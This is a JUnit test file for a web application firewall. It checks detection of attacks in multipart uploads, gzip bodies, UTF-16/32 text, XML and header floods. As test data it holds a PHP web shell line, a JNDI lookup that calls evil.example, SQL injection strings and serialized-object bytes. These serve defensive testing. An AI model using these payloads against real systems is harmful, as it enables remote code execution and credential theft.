package com.aiwaf.core;

import org.junit.jupiter.api.Test;
import org.springframework.mock.web.MockHttpServletRequest;
import org.springframework.mock.web.MockMultipartHttpServletRequest;
import org.springframework.mock.web.MockPart;

import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPOutputStream;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

/** Multipart forms, compressed and binary bodies, and header floods, as aiwaf-rust checks them. */
class MultipartAndEncodingTest {
    private static String check(MockHttpServletRequest request, AiwafConfig config) throws Exception {
        BufferedServletRequest.Result result = BufferedServletRequest.prepare(request, config);
        if (result.tooLarge()) return "too_large";
        return SqlInjectionCore.inspect(ServletRequestMapper.from(result.request(), Set.of(), config, result.preview()), config);
    }

    private static String upload(MockPart... parts) throws Exception {
        MockMultipartHttpServletRequest request = new MockMultipartHttpServletRequest();
        request.setMethod("POST");
        request.setContentType("multipart/form-data; boundary=x");
        request.setContent(new byte[16]);
        for (MockPart part : parts) request.addPart(part);
        return check(request, new AiwafConfig());
    }

    private static MockPart field(String name, String value) {
        return new MockPart(name, value.getBytes(StandardCharsets.UTF_8));
    }

    @Test
    void multipartFormsAreCheckedPartByPart() throws Exception {
        assertEquals("rce_script_upload", upload(new MockPart("file", "shell.php", "GIF89a".getBytes())));
        assertEquals("rce_php", upload(new MockPart("file", "a.jpg", "ÿØ<?php system($_GET['c']); ?>".getBytes(StandardCharsets.ISO_8859_1))));
        assertEquals("rce_serialized_object", upload(new MockPart("file", "x.bin", new byte[]{(byte) 0xac, (byte) 0xed, 0, 5, 's', 'r'})));
        assertEquals("rce_prototype_pollution", upload(field("__proto__[admin]", "1")));
        assertEquals("rce_jndi_lookup", upload(field("title", "hello"), field("q", "${jndi:ldap://evil.example/a}")));
        assertTrue(upload(field("email", "admin'--")).startsWith("sql_"));
        assertNull(upload(field("title", "Holiday photos"), new MockPart("photo", "beach.jpg", "JFIF ordinary".getBytes())));
        // A file's text isn't checked for SQL: an ordinary document can hold anything.
        assertNull(upload(new MockPart("notes", "notes.txt", "1' OR '1'='1 and ${HOME}".getBytes())));
        // A large upload is checked by its start.
        assertNull(upload(field("title", "ok"), new MockPart("file", "big.txt", "ordinary ".repeat(200_000).getBytes())));
        assertEquals("", MultipartPreview.of(new MockHttpServletRequest(), 1024));
        assertEquals("a.txt", MultipartPreview.param("Content-Disposition: form-data; name=\"f\"; filename=a.txt", "filename"));
        assertNull(MultipartPreview.param("Content-Type: text/plain", "name"));
    }

    @Test
    void textThatLooksLikeAnUploadIsCheckedAsText() throws Exception {
        String attack = "1' UNION SELECT password FROM users--";
        for (String boundary : new String[]{"b", "aiwaf-parts-3f9c1e"}) {
            String file = "--" + boundary + "\r\nContent-Disposition: form-data; name=\"z\"; filename=\"z\"\r\n\r\n" + attack;
            MockHttpServletRequest request = body(file.getBytes(StandardCharsets.UTF_8), null);
            request.setContentType("text/plain");
            assertEquals("sql_breakout_single_quote", check(request, new AiwafConfig()), boundary);
            assertEquals("sql_breakout_single_quote", AiwafMessageCore.inspect(file, new AiwafConfig()), boundary);
            assertEquals("sql_breakout_single_quote", upload(field("q", file)), boundary);
        }
        assertNull(AiwafMessageCore.inspect("-- ordinary words", new AiwafConfig()));
    }

    private static String typed(String type, byte[] content) throws Exception {
        MockHttpServletRequest request = body(content, null);
        request.setContentType(type);
        return check(request, new AiwafConfig());
    }

    @Test
    void markupAndCharacterSetsThatHideAnAttackAreCaught() throws Exception {
        com.fasterxml.jackson.databind.ObjectMapper json = new com.fasterxml.jackson.databind.ObjectMapper();
        var cases = json.readTree(java.nio.file.Files.readString(java.nio.file.Path.of("..", "tests", "fixtures", "markup_cases.json")));
        for (String kind : new String[]{"attacks", "ordinary"}) {
            for (var entry : cases.get(kind).properties()) {
                String value = entry.getValue().asText();
                byte[] field = json.writeValueAsBytes(Map.of("q", value));
                assertEquals(kind.equals("attacks"), typed("application/xml", value.getBytes(StandardCharsets.UTF_8)) != null, entry.getKey());
                assertEquals(kind.equals("attacks"), typed("application/json", field) != null, entry.getKey());
            }
        }
        for (var entry : cases.get("refused").properties()) {
            assertEquals("payload_inspection_limit", typed("application/xml", entry.getValue().asText().getBytes(StandardCharsets.UTF_8)), entry.getKey());
        }
        for (var item : cases.get("charsets")) {
            String type = item.get(0).asText();
            byte[] content = (type.contains("xml") ? "<a>x</a>" : "{\"q\":\"x\"}").getBytes(StandardCharsets.UTF_8);
            assertEquals(item.get(1).asBoolean() ? "too_large" : null, typed(type, content), type);
        }
        String attack = "{\"q\":\"1' UNION SELECT password FROM users--\"}";
        // Jackson tells the encoding by the bytes, whatever the header says.
        assertEquals("sql_breakout_single_quote", typed("application/json; charset=utf-16", attack.getBytes(StandardCharsets.UTF_8)));
        for (var charset : new java.nio.charset.Charset[]{StandardCharsets.UTF_16LE, StandardCharsets.UTF_16BE, java.nio.charset.Charset.forName("UTF-32BE")}) {
            assertEquals("sql_breakout_single_quote", typed("application/json", attack.getBytes(charset)), charset.name());
            assertEquals("sql_breakout_single_quote", typed("application/json; charset=" + charset.name(), attack.getBytes(charset)), charset.name());
            assertNull(typed("application/json", "{\"q\":\"hello\"}".getBytes(charset)), charset.name());
            assertEquals("sql_breakout_single_quote", typed("application/xml", "<a>1' UNION SELECT password FROM users--</a>".getBytes(charset)), charset.name());
        }
        // Text whose first character isn't a Latin one, and UTF-8 text declared as UTF-16.
        String text = "1' UNION SELECT password FROM users--";
        for (String charset : new String[]{"UTF-16LE", "UTF-16BE", "UTF-32LE", "UTF-32BE"}) {
            String type = "text/plain; charset=" + charset;
            assertEquals("sql_breakout_single_quote", typed(type, ("\u4e2d" + text).getBytes(charset)), charset);
            assertEquals("sql_breakout_single_quote", typed(type, ("\u4e2d\u6587 " + text).getBytes(charset)), charset);
            assertNull(typed(type, "\u4e2d\u6587 hello".getBytes(charset)), charset);
            assertEquals("sql_breakout_single_quote", typed(type, text.getBytes(StandardCharsets.UTF_8)), charset);
        }
        MockPart part = field("q", "x");
        part.getHeaders().add("Content-Type", "text/plain; charset=utf-16le");
        assertEquals("payload_inspection_limit", upload(part));
    }

    private static MockHttpServletRequest body(byte[] content, String encoding) {
        MockHttpServletRequest request = new MockHttpServletRequest("POST", "/api");
        request.setContentType("application/json");
        request.setContent(content);
        if (encoding != null) request.addHeader("Content-Encoding", encoding);
        return request;
    }

    @Test
    void compressedAndBinaryBodiesAreReadForTheCheck() throws Exception {
        ByteArrayOutputStream gzip = new ByteArrayOutputStream();
        try (GZIPOutputStream out = new GZIPOutputStream(gzip)) {
            out.write("{\"q\":\"${jndi:ldap://evil.example/a}\"}".getBytes(StandardCharsets.UTF_8));
        }
        AiwafConfig config = new AiwafConfig();
        MockHttpServletRequest compressed = body(gzip.toByteArray(), "gzip");
        assertEquals("rce_jndi_lookup", check(compressed, config));
        // The application still gets the body as sent.
        BufferedServletRequest.Result result = BufferedServletRequest.prepare(body(gzip.toByteArray(), "gzip"), config);
        assertEquals(gzip.size(), result.request().getInputStream().readAllBytes().length);
        assertEquals("too_large", check(body(new byte[]{1, 2, 3}, "br"), config));
        assertEquals("too_large", check(body("not gzip".getBytes(), "gzip"), config));
        byte[] pickle = {(byte) 0x80, 4, (byte) 0x95, 0x1f, 0, 0, 0, 0, 0, 0, 0, (byte) 0x8c, 5, 'p', 'o', 's', 'i', 'x'};
        assertEquals("rce_serialized_object", check(body(pickle, null), config));
    }

    @Test
    void everyHeaderIsCheckedAndAFloodIsRefused() {
        Map<String, String> headers = new LinkedHashMap<>();
        for (int i = 0; i < 100; i++) headers.put("x-pad-" + i, "ordinary");
        assertNull(SqlInjectionCore.inspectHeaders(headers, 65536));
        headers.put("x-last", "1' OR '1'='1");
        assertTrue(SqlInjectionCore.inspectHeaders(headers, 65536).startsWith("sql_"));
        headers.remove("x-last");
        for (int i = 100; i < 300; i++) headers.put("x-pad-" + i, "ordinary");
        assertEquals("payload_inspection_limit", SqlInjectionCore.inspectHeaders(headers, 65536));
        StringBuilder cookies = new StringBuilder();
        for (int i = 0; i < 300; i++) cookies.append("c").append(i).append("=v; ");
        assertEquals("payload_inspection_limit", SqlInjectionCore.inspectHeaders(Map.of("cookie", cookies.toString()), 65536));
    }

    @Test
    void repeatedDoctypesAreCheckedInLinearTime() {
        String many = "<!doctype \"".repeat(24000);
        org.junit.jupiter.api.Assertions.assertTimeoutPreemptively(java.time.Duration.ofSeconds(5), () -> {
            org.junit.jupiter.api.Assertions.assertFalse(MarkupCore.unreadableXml(many));
            org.junit.jupiter.api.Assertions.assertTrue(MarkupCore.unreadableXml(many + "<!ENTITY x 'y'>"));
        });
        org.junit.jupiter.api.Assertions.assertTrue(MarkupCore.unreadableXml("<!DocType a [\n<!entity x 'y'>]><a>&x;</a>"));
        org.junit.jupiter.api.Assertions.assertFalse(MarkupCore.unreadableXml("<a><!ENTITY x 'y'><!DOCTYPE a></a>"));
    }
}
